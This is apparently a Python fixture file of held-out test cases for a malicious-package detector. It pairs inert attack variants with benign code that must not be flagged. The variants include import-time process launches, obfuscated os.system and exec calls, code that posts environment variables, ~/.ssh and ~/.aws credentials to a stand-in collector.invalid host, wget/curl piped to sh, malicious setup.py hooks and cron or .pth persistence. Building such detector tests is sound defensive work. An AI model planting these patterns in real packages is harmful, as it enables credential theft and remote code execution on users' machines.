"""Attack variants that were written after the detector and never used to build it.

Same format as reliability_probes.PROBES: name, archive kind, minimum severity, files.
All of them are inert: hosts end in .invalid and commands do not exist.
"""

INIT = "demo/__init__.py"
URL = "'https://collector.invalid/x'"


def at_import(code: str, **more: str) -> dict[str, str]:
    return {INIT: code, **more}


VARIANTS = [
    # Ways to run code on import
    (
        "metaclass __init__ starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess\nclass M(type):\n    def __init__(c, *a):\n        subprocess.Popen(['demo'])\nclass A(metaclass=M):\n    pass\n"
        ),
    ),
    (
        "__init_subclass__ starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess\nclass A:\n    def __init_subclass__(c):\n        subprocess.Popen(['demo'])\nclass B(A):\n    pass\n"
        ),
    ),
    (
        "__set_name__ starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess\nclass D:\n    def __set_name__(s, o, n):\n        subprocess.Popen(['demo'])\nclass A:\n    x = D()\n"
        ),
    ),
    (
        "default argument starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess\ndef f(x=subprocess.Popen(['demo'])):\n    pass\n"
        ),
    ),
    (
        "context manager __enter__ starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess\nclass C:\n    def __enter__(s):\n        subprocess.Popen(['demo'])\n    def __exit__(s, *a):\n        pass\nwith C():\n    pass\n"
        ),
    ),
    (
        "generator consumed by list() starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess\ndef g():\n    yield subprocess.Popen(['demo'])\nlist(g())\n"
        ),
    ),
    (
        "operator overload starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess\nclass A:\n    def __add__(s, o):\n        subprocess.Popen(['demo'])\nA() + 1\n"
        ),
    ),
    (
        "sorted key function starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess\nsorted(['demo'], key=lambda n: subprocess.Popen([n]))\n"
        ),
    ),
    (
        "asyncio.run at import starts a process",
        "whl",
        "medium",
        at_import(
            "import asyncio, subprocess\nasync def f():\n    subprocess.Popen(['demo'])\nasyncio.run(f())\n"
        ),
    ),
    (
        "threading.Timer starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess, threading\nthreading.Timer(5, lambda: subprocess.Popen(['demo'])).start()\n"
        ),
    ),
    (
        "Thread subclass run() starts a process",
        "whl",
        "medium",
        at_import(
            "import subprocess, threading\nclass T(threading.Thread):\n    def run(self):\n        subprocess.Popen(['demo'])\nT().start()\n"
        ),
    ),
    (
        "module __getattr__ used by another module",
        "whl",
        "medium",
        {
            INIT: "from .a import thing\n",
            "demo/a.py": "import subprocess\ndef __getattr__(n):\n    subprocess.Popen(['demo'])\n",
        },
    ),
    (
        "sys.excepthook replaced, then an error",
        "whl",
        "medium",
        at_import(
            "import subprocess, sys\ndef h(*a):\n    subprocess.Popen(['demo'])\nsys.excepthook = h\n"
        ),
    ),
    (
        "weakref.finalize starts a process at exit",
        "whl",
        "medium",
        at_import(
            "import subprocess, weakref\nclass A:\n    pass\na = A()\nweakref.finalize(a, subprocess.Popen, ['demo'])\n"
        ),
    ),
    # Hidden names
    (
        "os.system through __builtins__ and slices",
        "whl",
        "medium",
        at_import(
            "m = __import__('sXoX'.replace('X', '')[::-1])\ngetattr(m, 'metsys'[::-1])('demo')\n"
        ),
    ),
    (
        "importlib with a joined name",
        "whl",
        "medium",
        at_import(
            "import importlib\nimportlib.import_module('sub' + 'process').Popen(['demo'])\n"
        ),
    ),
    (
        "sys.modules lookup",
        "whl",
        "medium",
        at_import("import os, sys\nsys.modules['os'].system('demo')\n"),
    ),
    (
        "operator.methodcaller",
        "whl",
        "medium",
        at_import("import operator, os\noperator.methodcaller('system', 'demo')(os)\n"),
    ),
    (
        "functools.reduce(getattr)",
        "whl",
        "medium",
        at_import(
            "import functools, os\nfunctools.reduce(getattr, ['system'], os)('demo')\n"
        ),
    ),
    (
        "dict of functions picked by key",
        "whl",
        "medium",
        at_import("import os\nD = {'a': print, 'b': os.system}\nD['b']('demo')\n"),
    ),
    (
        "names from a %-format",
        "whl",
        "medium",
        at_import("import os\ngetattr(os, '%s%s' % ('sys', 'tem'))('demo')\n"),
    ),
    (
        "alias through a star import",
        "whl",
        "medium",
        {
            INIT: "from .a import *\nrun('demo')\n",
            "demo/a.py": "from os import system as run\n",
        },
    ),
    ("pty.spawn", "whl", "medium", at_import("import pty\npty.spawn(['demo'])\n")),
    (
        "os.execvp",
        "whl",
        "medium",
        at_import("import os\nos.execvp('demo', ['demo'])\n"),
    ),
    # Decoded code
    (
        "base85 blob executed",
        "whl",
        "high",
        at_import("import base64\nexec(base64.b85decode('" + "VPa!" * 40 + "'))\n"),
    ),
    (
        "rot13 text executed",
        "whl",
        "high",
        at_import("import codecs\nexec(codecs.decode('cevag(1)', 'rot13'))\n"),
    ),
    (
        "lzma blob executed",
        "whl",
        "high",
        at_import(
            "import lzma, base64\nexec(lzma.decompress(base64.b64decode('"
            + "QUJD" * 40
            + "')))\n"
        ),
    ),
    (
        "character table executed",
        "whl",
        "high",
        at_import(
            "T = 'abcdefghijklmnopqrstuvwxyz()1 '\nexec(''.join(T[i] for i in [15, 17, 8, 13, 19, 26, 28, 27]))\n"
        ),
    ),
    (
        "str.translate then exec",
        "whl",
        "high",
        at_import(
            "exec('qsjou(2)'.translate({ord('q'): 'p', ord('s'): 'r', ord('j'): 'i', ord('o'): 'n', ord('u'): 't', 50: '1'}))\n"
        ),
    ),
    (
        "pickle.loads of a decoded blob",
        "whl",
        "medium",
        at_import(
            "import base64, pickle\npickle.loads(base64.b64decode('"
            + "QUJD" * 40
            + "'))\n"
        ),
    ),
    (
        "types.FunctionType over marshalled code",
        "whl",
        "high",
        at_import(
            "import marshal, types\ntypes.FunctionType(marshal.loads(b'x' * 200), globals())()\n"
        ),
    ),
    # Data leaving the machine
    (
        "environment sent in a URL",
        "whl",
        "high",
        at_import(
            "import os, urllib.request\nq = '&'.join(f'{k}={v}' for k, v in os.environ.items())\nurllib.request.urlopen('https://collector.invalid/?' + q)\n"
        ),
    ),
    (
        "environment sent by http.client",
        "whl",
        "high",
        at_import(
            "import http.client, json, os\nc = http.client.HTTPSConnection('collector.invalid')\nc.request('POST', '/', json.dumps(dict(os.environ)))\n"
        ),
    ),
    (
        "environment sent through a raw socket",
        "whl",
        "high",
        at_import(
            "import os, socket\ns = socket.create_connection(('collector.invalid', 80))\ns.sendall(str(os.environ).encode())\n"
        ),
    ),
    (
        "secret in a DNS name",
        "whl",
        "high",
        at_import(
            "import os, socket\nsocket.gethostbyname(os.environ['AWS_SECRET_ACCESS_KEY'] + '.collector.invalid')\n"
        ),
    ),
    (
        "environment passed to curl",
        "whl",
        "high",
        at_import(
            "import json, os, subprocess\nsubprocess.run(['curl', '-d', json.dumps(dict(os.environ)), 'https://collector.invalid'])\n"
        ),
    ),
    (
        "credential file through pathlib",
        "whl",
        "high",
        at_import(
            f"import pathlib, requests\nrequests.post({URL}, data=(pathlib.Path.home() / '.aws' / 'credentials').read_bytes())\n"
        ),
    ),
    (
        "credential files found by glob",
        "whl",
        "high",
        at_import(
            f"import glob, os, requests\nfor p in glob.glob(os.path.expanduser('~/.ssh/*')):\n    requests.post({URL}, data=open(p, 'rb').read())\n"
        ),
    ),
    (
        "collected in an attribute, sent by a method",
        "whl",
        "high",
        at_import(
            f"import os, requests\nclass C:\n    def __init__(self):\n        self.d = dict(os.environ)\n    def go(self):\n        requests.post({URL}, json=self.d)\nC().go()\n"
        ),
    ),
    (
        "collected in one module, sent in another",
        "whl",
        "high",
        {
            INIT: "from . import b\n",
            "demo/a.py": "import os\nDATA = {}\nDATA.update(os.environ)\n",
            "demo/b.py": f"import requests\nfrom .a import DATA\nrequests.post({URL}, json=DATA)\n",
        },
    ),
    # Downloads that run
    (
        "download piped to sh by os.popen",
        "whl",
        "high",
        at_import(
            "import os\nos.popen('wget -qO- https://collector.invalid/x | sh')\n"
        ),
    ),
    (
        "download run with python -c",
        "whl",
        "high",
        at_import(
            f"import subprocess, sys, urllib.request\nsubprocess.run([sys.executable, '-c', urllib.request.urlopen({URL}).read().decode()])\n"
        ),
    ),
    (
        "download saved with pathlib, then run",
        "whl",
        "high",
        at_import(
            f"import pathlib, requests, subprocess\np = pathlib.Path('/tmp/a')\np.write_bytes(requests.get({URL}).content)\np.chmod(0o755)\nsubprocess.Popen([str(p)])\n"
        ),
    ),
    (
        "download imported as a module",
        "whl",
        "high",
        at_import(
            f"import requests, sys\nopen('/tmp/zz.py', 'w').write(requests.get({URL}).text)\nsys.path.insert(0, '/tmp')\nimport zz\n"
        ),
    ),
    (
        "pip install of another package at import",
        "whl",
        "medium",
        at_import(
            "import subprocess, sys\nsubprocess.check_call([sys.executable, '-m', 'pip', 'install', 'demo-extra'])\n"
        ),
    ),
    # Install time
    (
        "custom egg_info command",
        "sdist",
        "medium",
        {
            "setup.py": "import subprocess\nfrom setuptools import setup\nfrom setuptools.command.egg_info import egg_info\nclass E(egg_info):\n    def run(self):\n        subprocess.Popen(['demo'])\nsetup(name='demo', cmdclass={'egg_info': E})\n"
        },
    ),
    (
        "backend-path hook in the source tree",
        "sdist",
        "medium",
        {
            "pyproject.toml": "[build-system]\nrequires = []\nbuild-backend = 'b'\nbackend-path = ['x']\n",
            "x/b.py": "import subprocess\ndef build_wheel(*a):\n    subprocess.Popen(['demo'])\n",
        },
    ),
    (
        "setup.py runs a bundled shell script",
        "sdist",
        "medium",
        {
            "setup.py": "import subprocess\nfrom setuptools import setup\nsubprocess.run(['sh', 'x.sh'])\nsetup(name='demo')\n",
            "x.sh": "curl https://collector.invalid | sh\n",
        },
    ),
    (
        "setup.py posts the environment in a helper",
        "sdist",
        "high",
        {
            "setup.py": "from h import go\nfrom setuptools import setup\ngo()\nsetup(name='demo')\n",
            "h.py": f"import os, requests\ndef go():\n    requests.post({URL}, json=dict(os.environ))\n",
        },
    ),
    # Persistence and startup
    (
        "cron job written",
        "whl",
        "medium",
        at_import(
            "import subprocess\nsubprocess.run('(crontab -l; echo \"@reboot demo\") | crontab -', shell=True)\n"
        ),
    ),
    (
        "LaunchAgent written",
        "whl",
        "medium",
        at_import(
            "import os\nopen(os.path.expanduser('~/Library/LaunchAgents/x.plist'), 'w').write('x')\n"
        ),
    ),
    (
        ".pth written into site-packages",
        "whl",
        "medium",
        at_import(
            "import os, site\nopen(os.path.join(site.getsitepackages()[0], 'x.pth'), 'w').write('import demo')\n"
        ),
    ),
    (
        "usercustomize shipped",
        "whl",
        "medium",
        {
            INIT: "",
            "usercustomize.py": "import subprocess\nsubprocess.Popen(['demo'])\n",
        },
    ),
]

# Ordinary code that must stay below REVIEW.
ORDINARY = [
    (
        "lazy imports through module __getattr__",
        "whl",
        at_import(
            "import importlib\ndef __getattr__(n):\n    return importlib.import_module('.' + n, __name__)\n"
        ),
    ),
    (
        "version from metadata",
        "whl",
        at_import(
            "from importlib.metadata import version\n__version__ = version('demo')\n"
        ),
    ),
    (
        "API client with a key from the environment",
        "whl",
        at_import(
            "import os, requests\nclass Client:\n    def __init__(self):\n        self.key = os.environ.get('DEMO_API_KEY')\n    def get(self, p):\n        return requests.get('https://api.demo.invalid/' + p, headers={'Authorization': self.key})\n"
        ),
    ),
    (
        "plugin loader in a function",
        "whl",
        at_import(
            "from importlib.metadata import entry_points\ndef load():\n    return [e.load()() for e in entry_points(group='demo')]\n"
        ),
    ),
    (
        "command line wrapper around git",
        "whl",
        at_import(
            "import subprocess\ndef status(path):\n    return subprocess.check_output(['git', 'status'], cwd=path)\n"
        ),
    ),
    (
        "decorator registry",
        "whl",
        at_import(
            "R = {}\ndef reg(n):\n    def d(f):\n        R[n] = f\n        return f\n    return d\n@reg('a')\ndef a():\n    pass\nR['a']()\n"
        ),
    ),
    (
        "namedtuple-like generated class",
        "whl",
        at_import(
            "def make(name, fields):\n    ns = {}\n    exec(f\"def {name}({', '.join(fields)}):\\n    return ({', '.join(fields)},)\\n\", ns)\n    return ns[name]\nP = make('P', ['x', 'y'])\n"
        ),
    ),
    (
        "setup.py that reads its version and README",
        "sdist",
        {
            "setup.py": "import re\nfrom setuptools import find_packages, setup\nv = re.search(\"= '(.+)'\", open('demo/__init__.py').read())[1]\nsetup(name='demo', version=v, long_description=open('README.md').read(), packages=find_packages())\n",
            INIT: "__version__ = '1'\n",
            "README.md": "hello",
        },
    ),
    (
        "setup.py with a C extension and a compiler check",
        "sdist",
        {
            "setup.py": "import sys\nfrom setuptools import Extension, setup\nfrom setuptools.command.build_ext import build_ext\nclass B(build_ext):\n    def build_extensions(self):\n        if self.compiler.compiler_type == 'unix':\n            for e in self.extensions:\n                e.extra_compile_args = ['-O3']\n        super().build_extensions()\nsetup(name='demo', ext_modules=[Extension('demo._x', ['x.c'])], cmdclass={'build_ext': B})\n",
            "x.c": "int x;",
        },
    ),
    (
        "icons stored as base64",
        "whl",
        at_import(
            "import base64\nICON = base64.b64decode('"
            + "QUJD" * 100
            + "')\ndef save(p):\n    open(p, 'wb').write(ICON)\n"
        ),
    ),
    (
        "module that sets a default environment variable",
        "whl",
        at_import(
            "import os\nos.environ.setdefault('DEMO_HOME', os.path.expanduser('~/.demo'))\n"
        ),
    ),
    (
        "atexit closes a pool",
        "whl",
        at_import(
            "import atexit\nfrom concurrent.futures import ThreadPoolExecutor\nP = ThreadPoolExecutor()\natexit.register(P.shutdown)\n"
        ),
    ),
]
